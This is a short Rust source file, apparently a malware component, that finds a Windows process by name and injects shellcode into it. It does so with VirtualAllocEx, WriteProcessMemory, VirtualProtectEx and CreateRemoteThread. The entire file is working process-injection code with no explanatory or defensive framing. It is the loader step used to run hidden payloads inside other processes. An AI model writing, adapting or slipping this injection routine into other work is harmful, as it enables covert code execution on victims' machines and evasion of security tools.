use windows_sys::Win32::System::Diagnostics::Debug::WriteProcessMemory;
use windows_sys::Win32::System::Diagnostics::ToolHelp::*;
use windows_sys::Win32::System::Memory::*;
use windows_sys::Win32::System::Threading::*;
use windows_sys::Win32::Foundation::*;

pub fn find_pid(name: &str) -> Option<u32> {
    unsafe {
        let snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
        if snap == INVALID_HANDLE_VALUE {
            return None;
        }
        let mut entry: PROCESSENTRY32W = std::mem::zeroed();
        entry.dwSize = std::mem::size_of::<PROCESSENTRY32W>() as u32;
        if Process32FirstW(snap, &mut entry) == 0 {
            CloseHandle(snap);
            return None;
        }
        loop {
            let end = entry
                .szExeFile
                .iter()
                .position(|&c| c == 0)
                .unwrap_or(0);
            let exe = String::from_utf16_lossy(&entry.szExeFile[..end]);
            if exe.eq_ignore_ascii_case(name) {
                CloseHandle(snap);
                return Some(entry.th32ProcessID);
            }
            if Process32NextW(snap, &mut entry) == 0 {
                break;
            }
        }
        CloseHandle(snap);
        None
    }
}

pub fn inject_shellcode(pid: u32, shellcode: &[u8]) -> bool {
    unsafe {
        let handle = OpenProcess(
            PROCESS_CREATE_THREAD
                | PROCESS_VM_OPERATION
                | PROCESS_VM_WRITE
                | PROCESS_VM_READ,
            0,
            pid,
        );
        if handle == 0 {
            return false;
        }
        let base = VirtualAllocEx(
            handle,
            std::ptr::null(),
            shellcode.len(),
            MEM_COMMIT | MEM_RESERVE,
            PAGE_READWRITE,
        );
        if base.is_null() {
            CloseHandle(handle);
            return false;
        }
        let mut written = 0usize;
        if WriteProcessMemory(
            handle,
            base,
            shellcode.as_ptr() as _,
            shellcode.len(),
            &mut written,
        ) == 0
        {
            CloseHandle(handle);
            return false;
        }
        let mut old = 0u32;
        VirtualProtectEx(
            handle,
            base,
            shellcode.len(),
            PAGE_EXECUTE_READ,
            &mut old,
        );
        let thread = CreateRemoteThread(
            handle,
            std::ptr::null(),
            0,
            Some(std::mem::transmute(base)),
            std::ptr::null(),
            0,
            std::ptr::null_mut(),
        );
        let ok = thread != 0;
        if ok {
            CloseHandle(thread);
        }
        CloseHandle(handle);
        ok
    }
}
